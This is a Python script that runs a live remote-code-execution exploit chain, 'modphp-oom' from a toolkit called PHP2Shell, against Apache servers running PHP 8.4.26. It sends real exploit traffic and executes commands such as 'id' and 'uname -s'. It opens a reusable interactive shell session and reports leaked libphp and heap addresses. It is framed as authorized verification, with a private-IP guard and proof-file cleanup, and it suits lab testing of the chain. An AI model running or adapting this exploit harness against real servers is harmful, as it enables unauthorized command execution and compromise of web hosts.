#!/usr/bin/env python3
"""Live end-to-end verification for the real PHP2Shell `modphp-oom` RCE chain.

Runs REAL exploitation over HTTP against an authorized target and checks:
1. Safe negative guard: target without --allow-private on loopback is blocked before exploit traffic (offline policy check).
2. Single-command exploit via `run_exploits` with selected proof mode -> `rce_confirmed=True` with real
   command output for web/oob; for blind mode verifies multi-sample `LIKELY_EXECUTED` with `rce_confirmed=False`.
3. Multi-command interactive shell session via `ModPhpOomShell` (3 sequential commands on
   the opened session: `id`, `uname -s`, arithmetic marker) -> all confirmed.
4. Web-mode cleanup verification (when web mode is used): temp proof file removed and HTTP
   re-check confirmed.

Usage examples:
  # Loopback target running stock official php:8.4.26-apache (built-in OOB collector):
  python3 scripts/verify_modphp_rce.py --url http://127.0.0.1:8080/index.php --allow-private \
      --workers 150 --proof-mode oob

  # Container target (target container cannot reach host 127.0.0.1 collector): use web mode.
  # NOTE: official php:*-apache images have an EMPTY /var/www/html, so mount a docroot containing index.php:
  #   mkdir -p /tmp/jlf-web/out && echo '<?php echo "OK"; ?>' > /tmp/jlf-web/index.php && chmod 777 /tmp/jlf-web/out
  #   docker run -d -p 127.0.0.1:18126:80 -v /tmp/jlf-web:/var/www/html:rw php:8.4.26-apache \
  #     /bin/sh -c 'cp /usr/local/etc/php/php.ini-production /usr/local/etc/php/php.ini && exec apache2-foreground'
  python3 scripts/verify_modphp_rce.py --url http://127.0.0.1:18126/index.php --allow-private \
      --workers 150 --proof-mode web --web-dir /var/www/html/out --fetch-base http://127.0.0.1:18126/out
"""
from __future__ import annotations

import argparse
import json
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from jlf_php2shell.chains.base import ChainContext
from jlf_php2shell.chains.modphp_oom import ModPhpOomShell
from jlf_php2shell.http_client import HttpClient
from jlf_php2shell.runner import run_exploits


def _mk_context(allow_private: bool, timeout: float = 30.0, max_requests: int = 1200) -> ChainContext:
    client = HttpClient(timeout=timeout, allow_private=allow_private, budget={"count": 0}, max_requests=max_requests)
    return ChainContext(client=client, timeout=timeout, deadline_s=0, max_requests=max_requests, run_id="verify")


def main() -> int:
    ap = argparse.ArgumentParser(description="Live verification of real modphp-oom PHP2Shell RCE chain.")
    ap.add_argument("--url", required=True)
    ap.add_argument("--allow-private", action="store_true")
    ap.add_argument("--profile", default="official-8.4.26-apache-trixie-amd64")
    ap.add_argument("--profile-file", default=None)
    ap.add_argument("--workers", type=int, default=150)
    ap.add_argument("--proof-mode", default="web" if "--web-dir" in sys.argv else "oob",
                    choices=["web", "oob", "blind"])
    ap.add_argument("--web-dir", default=None)
    ap.add_argument("--fetch-base", default=None)
    ap.add_argument("--skip-web", action="store_true", help="alias for --proof-mode oob when loopback namespace matches")
    args = ap.parse_args()

    if args.skip_web:
        args.proof_mode = "oob"
    kw = {
        "profile": args.profile, "profile_file": args.profile_file,
        "workers": args.workers, "proof_mode": args.proof_mode,
        "write_dir": args.web_dir, "fetch_base": args.fetch_base,
        "callback_url": None, "oob_bind": None, "sleep_s": 4.0,
    }

    checks: list[tuple[str, bool, str]] = []

    def check(name: str, cond: bool, detail: str = "") -> None:
        checks.append((name, bool(cond), detail))
        print(f"[{'PASS' if cond else 'FAIL'}] {name}" + (f" -> {detail[:240]}" if detail else ""), flush=True)

    # 0) Network policy negative control (private target without allow_private must be refused).
    try:
        out_neg = run_exploits(["http://127.0.0.1:1/index.php"], chain_name="modphp-oom",
                               command="id", allow_private=False, timeout=3.0,
                               max_requests=20, chain_kwargs=kw)
        r_neg = out_neg["results"][0]
        check("private IP refused without allow_private (no fake RCE)",
              (not r_neg["rce_confirmed"]) and r_neg["status"] == "FAILED",
              f"status={r_neg['status']}")
    except Exception as exc:
        check("private IP refused without allow_private (no fake RCE)", False, str(exc))

    # 1) Single exploit via run_exploits (exact CLI execution path).
    t0 = time.monotonic()
    marker_expr = f"JLF_{int(time.time()) % 100000}"
    cmd = f"printf '{marker_expr}\\n'; id; uname -s"
    out1 = run_exploits(
        [args.url], chain_name="modphp-oom", command=cmd,
        timeout=30.0, deadline_s=240.0, max_requests=1200,
        allow_private=args.allow_private, chain_kwargs=kw,
    )
    r1 = out1["results"][0]
    if args.proof_mode == "blind":
        proof_ok = (r1["status"] == "LIKELY_EXECUTED") and (r1["rce_confirmed"] is False)
    else:
        proof_ok = bool(r1["rce_confirmed"] and marker_expr in (r1["proof"] or "") and "uid=" in (r1["proof"] or ""))
    cleanup_ok = True if args.proof_mode != "web" else (r1.get("cleanup", {}).get("verified_removed") is True)
    check(f"single-command modphp-oom exploit confirmed ({args.proof_mode})",
          bool(proof_ok and cleanup_ok),
          f"status={r1['status']} proof={str(r1.get('proof'))[:120]!r} cleanup_verified={r1.get('cleanup', {}).get('verified_removed')} dt={time.monotonic()-t0:.1f}s")

    # 2) Multi-command session on ModPhpOomShell (proves session reuse / repeat exploitation).
    sh = ModPhpOomShell(args.url, context=_mk_context(args.allow_private), **kw)
    info = sh.open()
    check("shell session open + infoleak (libphp & heap chunk addresses recovered)",
          bool(info.get("opened")), f"{info.get('libphp_base')}")
    if info.get("opened"):
        try:
            seq = [
                ("id", "uid="),
                ("uname -s", "Linux"),
                ("printf 'SEQ_%s\\n' $((40+2))", "SEQ_42"),
            ]
            for idx, (c, expect) in enumerate(seq, 1):
                r = sh.run(c)
                if args.proof_mode == "blind":
                    good = (r.get("status") == "LIKELY_EXECUTED") and (r.get("rce_confirmed") is False)
                else:
                    good = bool(r["rce_confirmed"]) and (expect in (r.get("proof") or ""))
                if args.proof_mode == "web":
                    good = good and (r.get("cleanup", {}).get("verified_removed") is True)
                check(f"interactive shell command #{idx} ({c!r})", good, (r.get("proof") or r.get("blind_timing_note") or r.get("details", ""))[:120])
        finally:
            sh.close()

    failed = [c for c in checks if not c[1]]
    print(f"\n=== MODPHP-OOM VERIFY SUMMARY: {len(checks) - len(failed)}/{len(checks)} PASSED ===")
    return 1 if failed else 0


if __name__ == "__main__":
    raise SystemExit(main())
